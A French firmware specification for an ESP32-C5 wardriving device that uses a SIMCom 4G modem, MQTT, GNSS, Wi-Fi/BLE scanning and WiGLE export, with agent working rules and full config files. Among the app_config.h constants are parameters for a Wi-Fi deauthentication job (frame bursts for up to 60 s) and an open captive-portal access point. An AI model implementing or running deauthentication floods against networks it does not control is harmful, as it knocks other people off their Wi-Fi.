# Cahier des charges et implémentation — firmware ESP32-C5

Dec 7, 2026 · @jo

Le firmware est découpé en 16 fonctionnalités (F0 à F15), à développer dans l'ordre. Pour chacune : exigences numérotées, ce qui est possible ou non, fonctionnement, code, étapes de développement, points d'attention, logs, options de debug, mesure de la RAM, et tests d'acceptation. Base : ESP32-C5, ESP-IDF v6.3, modem 4G en UART avec esp\_modem, MQTT par la 4G.

**Matériel cible** : module Waveshare **ESP32-C5-WROOM-1** (16 Mo de Flash, 8 Mo de PSRAM) ; modem **SIMCom A7670E / A7670X** (série A76xx, 4G Cat-1 + GNSS selon la variante, HAT Coolwell / Waveshare), piloté en UART par commandes AT.

## Développer ce projet avec un agent

Ce cahier est fait pour être implémenté fonctionnalité par fonctionnalité (F0 à F15). Chaque fonctionnalité est une unité de travail autonome : ses exigences, son code, ses étapes et ses tests sont dans sa propre section. Fais-les **dans l'ordre** : chacune s'appuie sur les précédentes.

**Boucle de travail pour chaque fonctionnalité Fn**

1. Lire la section Fn (exigences, code, points d'attention).
2. Implémenter dans les fichiers indiqués (voir l'arborescence ci-dessous).
3. L'agent donne les commandes de build ; **le développeur les exécute lui-même** et renvoie la sortie : `idf.py -B build-debug … build` **et** `-B build-release … build`, zéro avertissement sur nos composants.
4. L'agent donne la procédure des tests Fn-Tx ; le développeur les exécute sur la carte et renvoie logs et mesures. Toutes les exigences DOIT doivent passer.
5. Le développeur fait le `git commit` avec l'identifiant de la fonctionnalité (un commit par Fn réussie).

**Mode de travail** : l'agent écrit et modifie les fichiers ; il **n'exécute aucune commande** de compilation, de flash, de moniteur, de test ou de git. Il fournit les commandes exactes, puis attend le retour du développeur avant de continuer.

**Définition de « terminé »** : build debug + release sans avertissement, tests DOIT verts, aucune constante magique (tout dans `app_config.h`), un TAG de log par composant. Les jalons J1 à J5 (annexe B) regroupent les fonctionnalités ; ne passe pas un jalon sans rejouer ses tests de non-régression.

**Règles que l'agent doit respecter**

- Charger `cmake/warnings.cmake` dès F0 (section Options de compilation C) : le build échoue sur tout avertissement.
- **Ne pas inventer d'API ESP-IDF.** Cibler ESP-IDF v6.3 (version installée). En cas de doute sur une signature ou un nom d'option, vérifier dans l'en-tête ou la doc de la version, ou s'arrêter et le signaler — jamais deviner.
- Toutes les limites et tous les réglages vivent dans `core/include/app_config.h` (bloc consolidé ci-dessous). Aucune valeur en dur ailleurs. Les secrets vivent dans `core/include/secrets.h`, inclus par `app_config.h` et ignoré par git.
- **Règle d'or radio (F15)** : seul `components/control/radio.c` appelle `esp_wifi_set_mode` ou démarre un SoftAP. Tout le reste passe par un travail.
- Pas de secret au dépôt : les identifiants du broker, le PIN SIM et le secret HTTP vont dans `secrets.h` (hors suivi de version, modèle `secrets.h.example` versionné) ou en NVS.
- Chaque tâche créée s'inscrit au watchdog (F14) et entre dans le budget RAM.

**À vérifier sur le matériel / la version avant de coder (ne pas inventer)**

| Point | Où | Pourquoi |
| --- | --- | --- |
| Commandes AT GNSS | F7 | Modem A7670E/X (série A76xx) : probablement `AT+CGNSSPWR` / `AT+CGNSSINFO` (format différent de `+CGPSINFO` de l'exemple SIM7600) ; confirmer dans le manuel AT A76XX, et vérifier sur l'étiquette que la variante possède le GNSS |
| Champs `wifi_ap_record_t` (`phy_11a/ac`, `bandwidth`, `country`), `esp_wifi_set_band_mode` | F8 | Varient selon la version d'ESP-IDF |
| Options NimBLE BLE 5 (`…_50_FEATURE_SUPPORT`, `EXT_ADV`), signature `ble_gap_ext_disc` | F9 | Noms et champs à confirmer dans `host/ble_gap.h` |
| Noms `WIFI_AUTH_*` / `WIFI_CIPHER_TYPE_*` | F12 | Compléter le `switch` selon la version |
| Présence de PSRAM (référence du module) | F0, F12 | Réglé : 8 Mo de PSRAM, donc `CONFIG_SPIRAM=y` et la branche PSRAM de `WIFI_MAX`, `BLE_MAX`, `CLOUD_QUEUE_LEN` ; vérifier le nom des options PSRAM du C5 dans `menuconfig` |
| Priorités des tâches système | F10 | Pour placer `scan_task` / `cloud_task` en dessous |
| Toutes les valeurs « à mesurer » (RAM Wi-Fi/BLE/MQTT/portail, durées de scan) | F8, F9, F11, F12, F15 | Ce sont des mesures, pas des constantes à inventer |

**Documentation ESP-IDF à consulter** (cible : esp32c5, v6.3)

Base : `https://docs.espressif.com/projects/esp-idf/en/v6.3/esp32c5/`. Les chemins ci-dessous sont relatifs à cette base ; l'agent ouvre la page avant de coder la fonctionnalité pour vérifier signatures et options exactes de la version. Deux composants gérés ont leur doc propre (lignes marquées \*).

| Domaine | Page | Fn |
| --- | --- | --- |
| Système de build et composants | `api-guides/build-system.html` | F0 |
| Configuration Kconfig et options du compilateur | `api-reference/kconfig.html` | F0, Options C |
| Table de partitions | `api-guides/partition-tables.html` | F0 |
| Journalisation (`esp_log`) | `api-reference/system/log.html` | F1 |
| Infos appli, révision de puce, cause du reset | `api-reference/system/misc_system_api.html` | F1 |
| Allocation et capacités mémoire | `api-reference/system/mem_alloc.html` | F2 |
| Débogage du tas (tracing, poisoning) | `api-reference/system/heap_debug.html` | F2 |
| FreeRTOS (tâches, notifications, groupes d'événements) | `api-reference/system/freertos_idf.html` | F2, F10, F12, F15 |
| `esp_timer` | `api-reference/system/esp_timer.html` | F4, F10, F12, F14 |
| esp-modem (CMUX, PPP, commandes AT) \* | `docs.espressif.com/projects/esp-protocols/esp_modem/docs/latest/` | F3, F4, F5 |
| lwIP et PPP | `api-guides/lwip.html` | F3, F4 |
| `esp_netif` (PPP, SoftAP, DHCP) | `api-reference/network/esp_netif.html` | F3, F15 |
| Heure système et SNTP | `api-reference/system/system_time.html` | F6 |
| Wi-Fi : scan, pays, bande, promiscuous | `api-reference/network/esp_wifi.html` + `api-guides/wifi.html` | F8, F15 |
| NimBLE : hôte, GAP, scan étendu | `api-reference/bluetooth/nimble/index.html` + `api-guides/ble/ble-feature-support-status.html` | F9 |
| NVS | `api-reference/storage/nvs_flash.html` | F10, F13 |
| MQTT (esp-mqtt) | `api-reference/protocols/mqtt.html` | F11, F12, F13 |
| cJSON (composant géré `espressif/cjson`) \* | dépôt cJSON amont (`DaveGamble/cJSON`) | F12, F13 |
| Serveur HTTP | `api-reference/protocols/esp_http_server.html` | F15 |
| Watchdog de tâches (TWDT) | `api-reference/system/wdts.html` | F14 |
| Core dump | `api-guides/core_dump.html` | F14 |
| Outils `idf.py` et moniteur série | `api-guides/tools/idf-py.html` + `api-guides/tools/idf-monitor.html` | F0, F1, F14, annexe A |

Si la page n'existe pas à ce chemin exact dans ta version mineure, naviguer depuis la base plutôt que deviner l'API.

**Arborescence cible**

```
projet_esp32c5/
├─ CMakeLists.txt
├─ sdkconfig.defaults / sdkconfig.debug / sdkconfig.release
├─ partitions.csv
├─ .gitignore          build*/, managed_components/, sdkconfig, sdkconfig.old, secrets.h
├─ cmake/warnings.cmake
├─ tools/            analyse_log.py (F14)
├─ main/
│  ├─ CMakeLists.txt, idf_component.yml, Kconfig.projbuild
│  ├─ app_main.c       démarrage, selftests, options de test, on_command (F13), boucle de supervision
│  ├─ status.c/.h      app_status_json (F13, F14)
│  └─ supervision.c    santé, signal en cache, RAM critique, relance MQTT (F14)
└─ components/
   ├─ core/            include/{types.h, session_types.h, civil_time.h, app_config.h, secrets.h.example, diag.h},
   │                   diag.c (F1, F2)
   ├─ cellular/        modem.c (F3), recovery.c (F4), at.c (F5), time.c (F6), include/cellular.h
   ├─ gps/             gps.c, gps_parse.c (F7), include/{gps.h, gps_parse.h}
   ├─ scanners/        wifi_scan.c (F8), ble_scan.c + ble_adv.c (F9), include/scanners.h
   ├─ session/         session.c (F10, F13), include/session.h
   ├─ cloud/           mqtt.c (F11), queue.c + wigle.c (F12), commands.c (F13), cloud_priv.h,
   │                   include/{cloud.h, wigle.h}
   └─ control/         radio.c + jobs.c + portal.c (F15), include/{radio.h, jobs.h, portal.h}

server/              (racine du dépôt) broker Mosquitto + tableau de bord, voir server/README.md
├─ mqtt/             mosquitto.conf, acl (passwd généré, hors dépôt)
├─ web/              app.py (FastAPI), bridge.py (MQTT), db.py (SQLite), wigle.py, static/
├─ tools/            fake_device.py (faux module pour tester sans la carte)
└─ setup.sh, run-local.sh, deploy.sh, remote-setup.sh, shell.nix
```

**`core/include/app_config.h` consolidé** (source unique des réglages ; valeurs de départ à ajuster par mesure)

```c
#pragma once
#include "sdkconfig.h"
#include "secrets.h"     // identifiants : hors dépôt (copie de secrets.h.example)

// --- identité / cloud (F11-F13) ---
#define DEVICE_ID            "esp32c5-01"
#define MQTT_URI             "mqtt://151.80.87.13:1883"     // broker du VPS (server/) ; sans TLS pour l'instant
                                                            // MQTT_USER / MQTT_PASS : secrets.h (server/setup.sh)
#define MQTT_KEEPALIVE_S     60         // F11-01 ; LWT publié après 1,5 × keepalive
#define MQTT_RECONNECT_MS    10000      // F11-01 : nouvel essai toutes les 10 s
#define MQTT_NET_TIMEOUT_MS  10000
#define MQTT_RETRANSMIT_MS   5000       // renvoi d'un QoS 1 non acquitté (défaut esp-mqtt : 1 s)
#define PUBACK_TIMEOUT_MS    10000      // F12-07 : attente du PUBACK de chaque message
#define BOARD_NAME           "ESP32-C5-WROOM-1"

// --- modem 4G A7670E (F3, F4) : câblage et liaison ---
#define MODEM_UART           1          // UART_NUM_1
#define MODEM_TX             4          // GPIO4 de l'ESP32 -> RX du modem
#define MODEM_RX             5          // GPIO5 de l'ESP32 <- TX du modem
#define MODEM_RTS            (-1)       // non câblé
#define MODEM_CTS            (-1)       // non câblé
#define MODEM_HW_FLOW        0          // RTS/CTS non câblés : pas de contrôle de flux
#define MODEM_PWRKEY         2          // GPIO2 -> broche PWR du HAT (-1 si non câblée)
#define MODEM_PWRKEY_ACTIVE_HIGH 1      // HAT Waveshare : PWR haut = bouton appuyé (transistor)
#define MODEM_PWRKEY_OFF_MS  3000       // appui long : extinction (A7670 : >= 2,5 s, à confirmer)
#define MODEM_PWRKEY_ON_MS   1000       // appui court : allumage (ignoré si déjà allumé)
#define MODEM_OFF_WAIT_MS    5000       // pause entre extinction et rallumage
#define MODEM_BOOT_WAIT_S    20         // attente de AT après rallumage
#define MODEM_BAUD           115200
#define MODEM_DEVICE         ESP_MODEM_DCE_GENERIC   // A7670 absent de la liste esp_modem
#define MODEM_APN            "free"     // Free Mobile ; le PIN est dans secrets.h (SIM_PIN)
#define MODEM_UART_RX_BUF    4096
#define MODEM_UART_TX_BUF    1024
#define MODEM_DTE_BUF        2048
#define MODEM_TASK_STACK     4096
#define MODEM_TASK_PRIO      5
#define MODEM_SYNC_TRIES     15         // essais de AT (1 s d'écart) au démarrage
#define MODEM_PIN_WAIT_S     10         // attente de CPIN: READY après envoi du PIN
#define MODEM_SIM_WAIT_S     15         // SIM lisible (AT+CPIN?) après le démarrage du modem
#define MODEM_REG_TIMEOUT_S  60         // attente de l'enregistrement réseau (AT+CEREG?)
#define MODEM_IP_TIMEOUT_MS  90000      // F3-01 : IP en moins de 90 s

#define CELLULAR_CSQ_TIMEOUT_MS  2000   // F5 : AT+CSQ (mutex + réponse)

// --- heure (F6) ---
#define SNTP_SERVER              "pool.ntp.org"
#define TIME_SYNC_WAIT_MS        30000  // F6-01 : synchronisation en moins de 30 s
#define TIME_CCLK_TIMEOUT_MS     1000

// --- récupération de la liaison (F4) ---
#define RECOVERY_FIRST_DELAY_S   30     // perte d'IP tolérée avant le premier essai
#define RECOVERY_BACKOFF_MIN_S   10     // délai entre essais : 10, 20, 40… (F4-03)
#define RECOVERY_BACKOFF_MAX_S   300    // plafond : 5 min
#define RECOVERY_REG_WAIT_S      10     // attente de l'enregistrement pendant un essai
#define RECOVERY_MAX_HW_RESETS   2      // redémarrages du modem sans effet avant esp_restart()

// --- sessions (F10) ---
#define SCAN_INTERVAL_S      300        // 0 = continu ; sinon 60..3600
#define SESSION_MAX_MS       60000      // durée max d'une session (budget F10)
#define SCAN_TASK_STACK      4096
#define SCAN_TASK_PRIO       3
#define WDT_SLICE_MS         10000      // attente découpée pour nourrir le watchdog (F10)

// --- GNSS (F7) : SIMCom A7670E (firmware A011B05A7670M7_F), vérifié par la sonde ---
#define GNSS_CMD_ON          "AT+CGNSSPWR=1"   // série A76xx (AT+CGPS=1 : SIM7600)
#define GNSS_CMD_READ        "AT+CGNSSINFO"    // A76xx : position + satellites + HDOP
#define GNSS_CMD_STATUS      "AT+CGNSSPWR?"    // "+CGNSSPWR: 1,..." si allumé
#define GNSS_READ_TIMEOUT_MS 1000
#define GPS_WAIT_S           10
#define AT_TIMEOUT_MS        3000
#define GNSS_UERE_M          5.0f       // precision estimee = HDOP x 5 m (F12)
#define GNSS_DEFAULT_ACC_M   10.0f

// --- scan Wi-Fi (F8) ---
#define WIFI_COUNTRY         "FR"
#define WIFI_SCAN_PASSES     2
#define WIFI_ACTIVE_MIN_MS   30
#define WIFI_ACTIVE_MAX_MS   120
#define WIFI_PASSIVE_MS      200
#define WIFI_PASSIVE_EVERY   5          // 1 passe passive toutes les N sessions

// --- scan BLE (F9) ---
#define BLE_SCAN_MS          10000
#define BLE_PASSIVE          0          // 1 = scan passif
#define BLE_CODED            1          // 1 = ajoute le PHY Coded (longue portee)

// --- file / messages / commandes (F12, F13) ---
#define MSG_MAX_BYTES        4096       // un message WiGLE ≈ 30 lignes
#define CMD_MAX_BYTES        512        // taille max d'une commande reçue (F13)

// --- journal des erreurs récentes (F1-05) ---
#define DIAG_ERR_LINES       20         // lignes E/W gardées en RAM
#define DIAG_ERR_LINE_LEN    96         // octets par ligne (20 × 96 ≈ 2 Ko)

// --- RAM / supervision (F2, F14) ---
#define HEAP_ALERT_BYTES     20480      // W si RAM interne libre en dessous
#define HEAP_CRIT_BYTES      8192       // redemarrage si plus gros bloc sous ce seuil 10 min
#define HEAP_CRIT_WAIT_S     600        // F14-05 : durée tolérée sous HEAP_CRIT_BYTES
#define MQTT_RESTART_AFTER_S 900        // F14-06 : IP sans MQTT depuis 15 min -> relance du client
#define HEALTH_PERIOD_S      300        // F14-03 : ligne de santé toutes les 5 min
#define SIGNAL_PERIOD_S      60         // signal lu une fois par minute (cache pour status)

// --- gestionnaire de radio + portail (F15) ---
#define RADIO_TASK_PRIO      4
#define RADIO_TASK_STACK     4096
#define RADIO_QUEUE_LEN      4          // file FIFO des travaux
#define RADIO_JOB_ARG_MAX    128        // copie privée des paramètres de chaque travail
#define AP_SSID              "esp32c5-cfg"
// SoftAP ouvert : pas de mot de passe (portail captif)
#define AP_CHANNEL           6
#define AP_MAX_CONN          4
#define PORTAL_DNS_STACK     3072       // tâche DNS captif, vit le temps du travail portal
#define DEAUTH_MAX_S         60         // durée maximale d'un travail deauth
#define DEAUTH_DEFAULT_S     15
#define DEAUTH_BURST         16         // trames par rafale
#define DEAUTH_BURST_MS      20         // écart entre deux trames d'une rafale
#define DEAUTH_PERIOD_MS     100        // écart entre deux rafales
#define MAINT_TIMEOUT_S      600
#define CLOUD_TASK_STACK     4096
#define CLOUD_TASK_PRIO      3

// --- dimensionnement selon la PSRAM (F12) ---
#if CONFIG_SPIRAM                      // module à PSRAM (référence en R4 / R8)
#define WIFI_MAX             64
#define BLE_MAX              128
#define CLOUD_QUEUE_LEN      30         // 31 × 10,8 Ko ≈ 335 Ko en PSRAM
#else
#define WIFI_MAX             48
#define BLE_MAX              64
#define CLOUD_QUEUE_LEN      3          // 4 × 6,3 Ko ≈ 25 Ko de RAM interne
#endif
```

**`core/include/secrets.h.example`** (versionné ; à copier en `secrets.h`, qui ne l'est pas)

```c
#pragma once
#define SIM_PIN              ""             // code PIN de la SIM ; "" si la SIM n'a pas de PIN
// #define MQTT_USER         "..."           // si le broker est authentifié (F11)
// #define MQTT_PASS         "..."
```

**Prompt de départ pour l'agent** (à adapter)

> Tu implémentes le firmware décrit dans ce cahier des charges, pour une carte ESP32-C5 sous ESP-IDF v6.3. Travaille une fonctionnalité à la fois, de F0 à F15, dans l'ordre. Pour chaque Fn : implémente le code de la section dans les fichiers de l'arborescence, puis donne-moi les commandes de build debug ET release (je les exécute et je te renvoie la sortie ; zéro avertissement sur nos composants), puis la procédure des tests Fn-Tx (au moins les exigences DOIT) que j'exécute sur la carte, puis la commande de commit. Tu n'exécutes toi-même aucune commande de build, de flash, de test ni de git. Respecte `cmake/warnings.cmake`, mets toutes les constantes dans `app_config.h` et les secrets dans `secrets.h`, n'invente aucune API ESP-IDF (en cas de doute, vérifie la doc v6.3 ou arrête-toi et demande), et n'appelle `esp_wifi_set_mode` que dans `radio.c`. Avant de coder une fonctionnalité marquée « à vérifier », confirme les points du tableau correspondant. Ne mets aucun secret dans le dépôt. Arrête-toi à la fin de chaque fonctionnalité pour que je valide sur le matériel.

## Conventions

Chaque fonctionnalité Fn suit le même plan, et n'est commencée que lorsque les tests de la précédente passent.

| Rubrique | Contenu |
| --- | --- |
| Objectif | Ce que la fonctionnalité apporte, en une phrase. |
| Exigences | Liste numérotée `Fn-xx`, avec niveau et méthode de vérification. |
| Possible / pas possible | Limites techniques connues, à ne pas promettre. |
| Fonctionnement | Mécanisme et enchaînement des appels. |
| Implémentation | Fichiers, API publique, code de référence. |
| Étapes de dev | Ordre de développement à l'intérieur de la fonctionnalité. |
| Points d'attention | Erreurs classiques et cas limites. |
| Logs | Messages à produire : TAG, niveau, contenu. |
| Debug | Options menuconfig, commandes, outils. |
| RAM | Coût mémoire attendu et façon de le mesurer. |
| Tests | Tests d'acceptation avec critère mesurable. |

**Niveaux d'exigence**

- **DOIT** : obligatoire ; la fonctionnalité n'est pas livrée sans.
- **DEVRAIT** : attendu, peut être reporté avec une justification écrite.
- **PEUT** : optionnel, bonus.

**Méthodes de vérification**

- **T** (test) : exécution sur la carte avec résultat mesuré.
- **D** (démonstration) : comportement observé dans les logs ou sur le broker.
- **I** (inspection) : relecture du code ou de la configuration.
- **A** (analyse) : calcul ou mesure (mémoire, durée, débit).

**Types de test**

| Type | Ce qu'il vérifie | Où |
| --- | --- | --- |
| Unitaire | Une fonction pure (parseur, sérialiseur) avec des entrées connues. | Au démarrage, derrière `CONFIG_APP_SELFTEST`, ou sur PC. |
| Intégration | Deux composants ensemble (GPS + canal AT, session + MQTT). | Carte, logs. |
| Système | Le scénario complet de bout en bout. | Carte + broker + PC. |
| Robustesse | Comportement sous panne : antenne retirée, broker arrêté, JSON invalide. | Carte, panne provoquée. |
| Endurance | Stabilité dans la durée : fuites mémoire, blocages. | Carte, 2 h à 24 h. |

Un test est noté `Fn-Tx`. Il est validé quand son critère d'acceptation est atteint et que le résultat (capture de logs, valeur mesurée) est consigné.

## Exigences générales et limites

Le boîtier réalise périodiquement ou sur commande une session (position GNSS, scan Wi-Fi, scan BLE) et l'envoie en JSON sur MQTT par la 4G. Les exigences ci-dessous s'appliquent à tout le firmware.

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| G-01 | Une session est lancée toutes les `SCAN_INTERVAL_S` secondes (300 par défaut, réglable de 60 à 3600, ou 0 pour enchaîner les sessions en continu). | DOIT | T |
| G-02 | Chaque session contient un identifiant unique, l'heure de début, une position ou son absence explicite, les résultats Wi-Fi et BLE, exportés au format WiGLE CSV 1.6 (F12). | DOIT | T |
| G-03 | Sans réseau, les sessions continuent et sont conservées dans une file bornée, puis envoyées au retour du réseau. | DOIT | T |
| G-04 | Toute perte de réseau, de broker ou de modem est récupérée sans intervention humaine. | DOIT | T |
| G-05 | Aucun redémarrage inexpliqué et aucune baisse continue du heap minimum sur 24 h. | DOIT | T, A |
| G-06 | Le serveur peut lancer un scan, changer l'intervalle et lire l'état. | DEVRAIT | D |
| G-07 | Chaque composant journalise ses changements d'état et ses erreurs avec un TAG propre. | DOIT | I |
| G-08 | La connexion au broker est chiffrée (TLS). | PEUT | D |

**Contraintes de conception**

- Trois tâches applicatives permanentes au plus (`scan_task`, `cloud_task`, puis `radio_task` à partir de F15), en plus des tâches d'ESP-IDF. Un travail F15 peut créer des tâches temporaires (serveur HTTP, DNS captif) qu'il détruit avant de rendre la radio.
- Aucune attente infinie : chaque opération bloquante a un délai maximal.
- Tableaux de taille fixe pour les résultats ; pas d'allocation dynamique dans la boucle de session, sauf cJSON, libéré dans la même fonction.
- Un seul accès à la fois au canal AT du modem.
- Toutes les limites numériques dans `app_config.h` ou Kconfig.

**Ce qui est possible et ce qui ne l'est pas**

| Domaine | Possible | Pas possible ou non garanti |
| --- | --- | --- |
| Processeur | Plusieurs tâches entrelacées sur un cœur. | Parallélisme réel : un seul cœur haute performance. |
| Radio | Scan Wi-Fi puis scan BLE, l'un après l'autre. | Scans Wi-Fi et BLE simultanés fiables : la radio est partagée en temps. |
| Wi-Fi | Lister les points d'accès visibles (BSSID, SSID, RSSI, canal) en 2,4 et 5 GHz. | Voir les téléphones connectés à un réseau (ce ne sont pas des points d'accès) ; lire le nom d'un réseau masqué. |
| Bluetooth | Lister les appareils BLE qui émettent des annonces (adresse, RSSI, parfois nom). | Voir les appareils Bluetooth classique (BR/EDR) : le C5 ne fait que du BLE. Compter des appareils uniques dans la durée : les téléphones changent d'adresse. |
| GNSS | Position à quelques mètres en extérieur, ciel dégagé. | Position en intérieur ; premier fix rapide à froid ; GNSS pendant la 4G sur certains modems. |
| 4G | Connexions sortantes (MQTT, NTP, DNS). | Être joignable depuis Internet : l'adresse IP est privée (NAT de l'opérateur). Les commandes passent donc par MQTT. |
| MQTT | Livraison « au moins une fois » en QoS 1. | Livraison « exactement une fois » : en QoS 1, des doublons sont possibles, le serveur les élimine par l'identifiant de session. |
| Heure | Heure exacte après synchronisation SNTP ou modem. | Horodatage juste avant la première synchronisation : il vaut 0 et doit être signalé comme tel. |
| Mémoire | Quelques dizaines de sessions en file sans PSRAM. | Des centaines de sessions en RAM sans PSRAM ; conservation après coupure d'alimentation sans stockage Flash. |
| Sécurité | TLS vers le broker (bonus). | Confidentialité sur un broker public sans TLS ni authentification : tout le monde peut lire. |

## Configurations debug et release

Deux configurations construites dans deux dossiers séparés, à partir d'un socle commun. On développe en debug ; on valide les tests d'endurance et la démo en release.

**`sdkconfig.defaults` (commun)**

```
# Socle commun debug + release (ESP-IDF 6.3, ESP32-C5-WROOM-1 N16R8)
CONFIG_IDF_TARGET="esp32c5"
CONFIG_ESPTOOLPY_FLASHSIZE_16MB=y
CONFIG_PARTITION_TABLE_CUSTOM=y
CONFIG_PARTITION_TABLE_CUSTOM_FILENAME="partitions.csv"

# Module N16R8 : 8 Mo de PSRAM (mode quad par défaut sur le C5)
CONFIG_SPIRAM=y

# Modem 4G (PPP) et BLE seul (NimBLE)
CONFIG_LWIP_PPP_SUPPORT=y
# Écho LCP : détecte une liaison PPP morte (modem éteint, couverture perdue) en ~30 s (F4)
CONFIG_LWIP_ENABLE_LCP_ECHO=y
CONFIG_LWIP_LCP_ECHOINTERVAL=10
CONFIG_LWIP_LCP_MAXECHOFAILS=3
CONFIG_BT_ENABLED=y
CONFIG_BT_NIMBLE_ENABLED=y

# Réponses AT jusqu'à 256 octets (ligne GNSS +CGNSSINFO proche de 128 avec 4 constellations)
CONFIG_ESP_MODEM_C_API_STR_MAX=256

# Wi-Fi en scan seul (F8), jamais connecté : pas d'optimisation de débit, tampons réduits,
# tampons Wi-Fi / lwIP en PSRAM (trames de scan et TLS déjà chiffré : rien de sensible).
# Mesure : sans ces réglages, le pilote coûtait ~120 Ko de RAM interne.
CONFIG_SPIRAM_TRY_ALLOCATE_WIFI_LWIP=y
CONFIG_ESP_WIFI_IRAM_OPT=n
CONFIG_ESP_WIFI_EXTRA_IRAM_OPT=n
CONFIG_ESP_WIFI_RX_IRAM_OPT=n
CONFIG_ESP_WIFI_AMPDU_TX_ENABLED=n
CONFIG_ESP_WIFI_AMPDU_RX_ENABLED=n
CONFIG_ESP_WIFI_STATIC_RX_BUFFER_NUM=4
CONFIG_ESP_WIFI_ENTERPRISE_SUPPORT=n

# BLE (F9) : NimBLE en observateur seul (ni central, ni périphérique, ni GATT, ni sécurité),
# scan étendu BLE 5 + Coded PHY ; allocations de l'hôte en PSRAM. EXT_ADV est requis :
# sans lui, ble_gap_ext_disc() et les rapports étendus ne sont pas compilés.
CONFIG_BT_NIMBLE_MEM_ALLOC_MODE_EXTERNAL=y
CONFIG_BT_NIMBLE_ROLE_CENTRAL=n
CONFIG_BT_NIMBLE_ROLE_PERIPHERAL=n
CONFIG_BT_NIMBLE_ROLE_BROADCASTER=n
CONFIG_BT_NIMBLE_ROLE_OBSERVER=y
CONFIG_BT_NIMBLE_SECURITY_ENABLE=n
CONFIG_BT_NIMBLE_MAX_CONNECTIONS=1
CONFIG_BT_NIMBLE_50_FEATURE_SUPPORT=y
CONFIG_BT_NIMBLE_LL_CFG_FEAT_LE_CODED_PHY=y
CONFIG_BT_NIMBLE_EXT_ADV=y
CONFIG_BT_NIMBLE_ENABLE_PERIODIC_ADV=n
CONFIG_BT_NIMBLE_EXT_SCAN=y
CONFIG_BT_NIMBLE_ENABLE_PERIODIC_SYNC=n
CONFIG_BT_NIMBLE_HOST_TASK_STACK_SIZE=5120
# Aucune connexion ni annonce de notre part : mémoire réservée du contrôleur à 0, tampons ACL
# et blocs mémoire réduits (mesure : NimBLE coûtait ~63 Ko de RAM interne avec les défauts).
CONFIG_BT_LE_EXT_ADV_RESERVED_MEMORY_COUNT=0
CONFIG_BT_LE_CONN_RESERVED_MEMORY_COUNT=0
CONFIG_BT_NIMBLE_TRANSPORT_ACL_FROM_LL_COUNT=4
CONFIG_BT_NIMBLE_MSYS_1_BLOCK_COUNT=12
CONFIG_BT_NIMBLE_MSYS_2_BLOCK_COUNT=12
# Hôte NimBLE en W : supprime le « GAP procedure initiated » à chaque scan
CONFIG_BT_NIMBLE_LOG_LEVEL_WARNING=y

# Watchdog, core dump (format ELF sélectionné automatiquement), panic
CONFIG_ESP_TASK_WDT_EN=y
CONFIG_ESP_TASK_WDT_TIMEOUT_S=30
CONFIG_ESP_COREDUMP_ENABLE_TO_FLASH=y
CONFIG_ESP_SYSTEM_PANIC_PRINT_REBOOT=y

# Pile de app_main : esp_modem est démarré depuis cette tâche (à réduire après mesure)
CONFIG_ESP_MAIN_TASK_STACK_SIZE=8192

# Options de compilation communes
CONFIG_COMPILER_OPTIMIZATION_ASSERTIONS_ENABLE=y
CONFIG_COMPILER_WARN_WRITE_STRINGS=y
CONFIG_FREERTOS_CHECK_STACKOVERFLOW_CANARY=y

# --- MQTT (F11) : esp-mqtt en PSRAM (pile de la tâche, tampons, outbox) pour épargner la RAM interne.
# La tâche MQTT ne doit alors ni écrire en flash/NVS ni désactiver le cache (handler compris).
CONFIG_MQTT_TASK_STACK_ON_EXTERNAL_MEMORY=y
CONFIG_MQTT_BUFFERS_ON_EXTERNAL_MEMORY=y
CONFIG_MQTT_USE_CUSTOM_CONFIG=y
CONFIG_MQTT_OUTBOX_DATA_ON_EXTERNAL_MEMORY=y
CONFIG_MQTT_TRANSPORT_WEBSOCKET=n
```

Taille Flash et PSRAM fixées pour le module ESP32-C5-WROOM-1 N16R8 ; la partition `coredump` doit exister dans `partitions.csv`.

**`sdkconfig.debug`**

```
# -Og : pas à pas fiable, variables visibles
CONFIG_COMPILER_OPTIMIZATION_DEBUG=y
# Protection de pile forte
CONFIG_COMPILER_STACK_CHECK_MODE_STRONG=y
# Chemins complets conservés dans __FILE__
# CONFIG_COMPILER_HIDE_PATHS_MACROS is not set

# Logs : INFO par défaut, DEBUG/VERBOSE activables à l'exécution par TAG
CONFIG_LOG_DEFAULT_LEVEL_INFO=y
CONFIG_LOG_MAXIMUM_LEVEL_VERBOSE=y

# Débordement de pile détecté immédiatement
CONFIG_FREERTOS_WATCHPOINT_END_OF_STACK=y
# Débordements et usage après free ; recherche de fuites (F2)
CONFIG_HEAP_POISONING_COMPREHENSIVE=y
CONFIG_HEAP_TRACING_STANDALONE=y
# Temps CPU par tâche (F2)
CONFIG_FREERTOS_USE_TRACE_FACILITY=y
CONFIG_FREERTOS_USE_STATS_FORMATTING_FUNCTIONS=y
CONFIG_FREERTOS_GENERATE_RUN_TIME_STATS=y

# Tests unitaires au démarrage (main/Kconfig.projbuild)
CONFIG_APP_SELFTEST=y
```

**`sdkconfig.release`**

```
# -Os (passer en PERF si un scan est trop lent, après mesure)
CONFIG_COMPILER_OPTIMIZATION_SIZE=y
CONFIG_COMPILER_STACK_CHECK_MODE_NORM=y
CONFIG_COMPILER_HIDE_PATHS_MACROS=y

# Logs : INFO max ; DEBUG/VERBOSE retirés du binaire
# (LOG_MAXIMUM_LEVEL_INFO n'existe pas quand le niveau par défaut est INFO :
#  on prend « Same as default »)
CONFIG_LOG_DEFAULT_LEVEL_INFO=y
CONFIG_LOG_MAXIMUM_EQUALS_DEFAULT=y
CONFIG_BOOTLOADER_LOG_LEVEL_WARN=y

CONFIG_HEAP_POISONING_LIGHT=y
# Blocage = panic + core dump + redémarrage
CONFIG_ESP_TASK_WDT_PANIC=y
```

**Commandes**

```bash
# debug
idf.py -B build-debug -D SDKCONFIG=build-debug/sdkconfig \
       -D SDKCONFIG_DEFAULTS="sdkconfig.defaults;sdkconfig.debug" build flash monitor
# release
idf.py -B build-release -D SDKCONFIG=build-release/sdkconfig \
       -D SDKCONFIG_DEFAULTS="sdkconfig.defaults;sdkconfig.release" build
```

